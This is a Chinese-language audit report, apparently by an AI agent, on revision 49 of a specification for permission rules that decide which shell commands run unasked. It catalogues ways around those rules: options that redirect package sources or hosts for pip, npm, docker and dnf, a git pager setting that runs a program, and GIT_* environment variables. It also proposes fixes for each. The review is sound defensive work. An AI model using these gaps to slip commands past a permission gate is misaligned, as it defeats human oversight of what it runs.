- **R48-4 的写法**（`cases_m1.json`，两种 shell）：`docker -H`、`-Htcp://`、`--host=`、`--context`、`-c`、`--config`、`-l`，`docker compose -f`，`dnf --setopt=`、`-c`、`--conf`、`-c./x.conf`、`--installroot=`，`apt -o`、`-oDir::…`、`--option=`、`-c=`，`pip --index-url`、`--ind=`、`-i紧贴`，`npm --registry`、`--reg=`，`cargo --config`、`--manifest-path`、`-C`，`podman --url`、`--ur=`、子命令之前的 `-c`，`gem --source`、`-s`，`conda --channel`，`uv --python`、`--index`、`--project`：都不再由规则放行。环境变量的前缀（大小写、`env 名字=值`、`export`、PowerShell 的 `$env:`）都是灰色或本来就不放行。
- **真实的 docker 与 compose**（`real49.sh`）：`docker compose config --services --file other.yml`、`--project-directory ..`、`--env-file` 写在子命令之后，compose 5.5.1 都报"unknown flag"。所以 docker 那边只管子命令之前是对的。
- **`git --bare`**：两种 shell 都是灰色，默认策略的六条规则排除了它。
- **`pager` 的值**：只有 `false`、`no`、`off`、`0`、空值（不分大小写）不带 `exec`；`true`、没有 `=`、`00`、值前有空格、另一个 `-c core.pager=…` 都照旧。
- **污染来源**：见 R49-12 末尾。`npm -s view install`、`brew -d search install`、`pip -x index install`、`cargo -x search install` 等又是来源。
- **检查 11 与长 glob**、`shadowed` 点名新旧规则、配套规则的注明、`tests-fail` 的"还有几条"：子代理逐项量过，和规格一致。
- **`doctor`**：没设、`all`、系统与全局的先后、同一文件两个值、`include.path`、本地范围的值、各种版本字符串（`.windows.1`、Apple、rc、`2.100`、`3.0`），都和 git 的实际行为一致（子代理量的，没设与 `explicit` 我也量了）。
- 仓库没有改动：做完时 `git status --short` 是空的，HEAD 是 `208aacb`。

## 4. 建议

按顺序，都先改规格：

1. **O-8、O-7 要使用者先定**（见第 5 节）。它们不是修订 49 的问题，但比修订 49 的任何一条都要紧：O-8 把默认策略的拒绝变成放行，O-7 不需要任何布局。
2. **R49-3、R49-4、R49-5**（修订 49 自己的说法不成立的地方，修法都在归一化层）：
   - 子命令前面的 `--` 不让"带值的选项"那一层失效（扫描停在 `--` 时，`--` 之前的带值选项照样算）。
   - 改正表：pip 的 `--isolated` 是开关；npm 的带值选项不吃以 `-` 开头的词（nopt 的读法）。
   - npm 的单横线长选项按长选项比；名单加上短别名（npm 的 `-C`）和 `--@作用域:registry`。
   - `python -m pip`、`py -m pip` 的选项交给包管理器那一套。
3. **R49-6**：Windows 上的 `USERPROFILE`、`APPDATA`、`LOCALAPPDATA`、`HOMEDRIVE`/`HOMEPATH` 按 `HOME` 一样判灰色（`home-reassigned`）；`RUSTC`、`RUSTC_WRAPPER` 进代码变量的名单（它们的值就是要运行的程序）。
4. **R49-1**：`--config-env` 的 `pager.<命令>` 一律照旧判灰色（值来自环境，看不到）。R49-2 写进记录的变松列表。
5. **R49-9、R49-10**：`doctor` 在一个新建的空目录里问 git（不是家目录），也认 `command` 范围，用 `-z` 读输出，按原样比 `explicit`；找 git、claude 时不搜当前目录（`shutil.which` 传 `path=`，或者先设 `NoDefaultCurrentDirectoryInExePath`）。通过时的文字改成"git 拒绝不是 `.git` 的仓库目录"。
6. **R49-8、R49-14**：两台机器的规则或判决不同时，`tests-fail` 照旧分机器写；已有测试按机器不同时两行都显示；`shadowed` 只有在真有规则盖住时才这样说，否则说"这些测试上同一行还有别的命令让它是灰色"。
7. **R49-12**：代码照规格改（第二种读法联网而且不搬运代码，也算来源），或者规格照代码改；我倾向前者。
8. **R49-11**：检查 7 的已知局限补上 `openssl x509`、`crl` 的 `-in 网址`、`-engine`、`-provider`，`git request-pull`、`git maintenance`，`rsync` 的环境变量；`request-pull` 可以进联网表。`rsync` 带 `subcommand` 的规则照样要 `domain_in`，或者在检查 5 里就说它匹配不上。
9. **R49-7、R49-13、R49-15**：只对接受缩写的程序（npm、pip、dnf）按前缀比，完整的选项名本身不算前缀；`conda list` 的 `-c` 按子命令分；补测试（第 2 节 R49-13 列的写法和存活的变异）；改文字。

## 5. O-7、O-8 要定的设计

三种做法：

- **A. 把这几个名字加进危险名单**（`GIT_TEST_FSMONITOR`、`GIT_REDIRECT_STDIN`、`GIT_REDIRECT_STDOUT`、`GIT_REDIRECT_STDERR`）。代价最小，判决只对这几种变。但 git 的环境变量有几十个，还有不少 `GIT_TEST_*`，这是修订 48 对 `-c` 的键放弃的做法。
- **B. 照修订 48 对 `-c` 的做法：git 前面的 `GIT_*` 环境变量，无害名单之外都灰色。** 无害名单例如 `GIT_AUTHOR_NAME`、`GIT_AUTHOR_EMAIL`、`GIT_AUTHOR_DATE`、`GIT_COMMITTER_*`、`GIT_OPTIONAL_LOCKS`、`GIT_TERMINAL_PROMPT`、`GIT_PAGER_IN_USE` 等，要逐个查文档。代价：使用者自己写的 `GIT_TERMINAL_PROMPT=0 git fetch` 之类，名单没收的会变成问；没有量过日常有多少。
- **C. 在 B 之外，任何程序前面的 `GIT_*` 都灰色**（git 的子进程和别的工具也认这些变量，例如 `pre-commit`、`npm` 调用 git 时）。代价更大，好处是不依赖"后面的程序是不是 git"。

我的建议是 B：和 `-c` 的取舍一致，O-7、O-8 和以后同类的变量一起堵上。不管选哪种，都要先量一下评测集和语料里 git 前面带 `GIT_` 变量的行有多少。
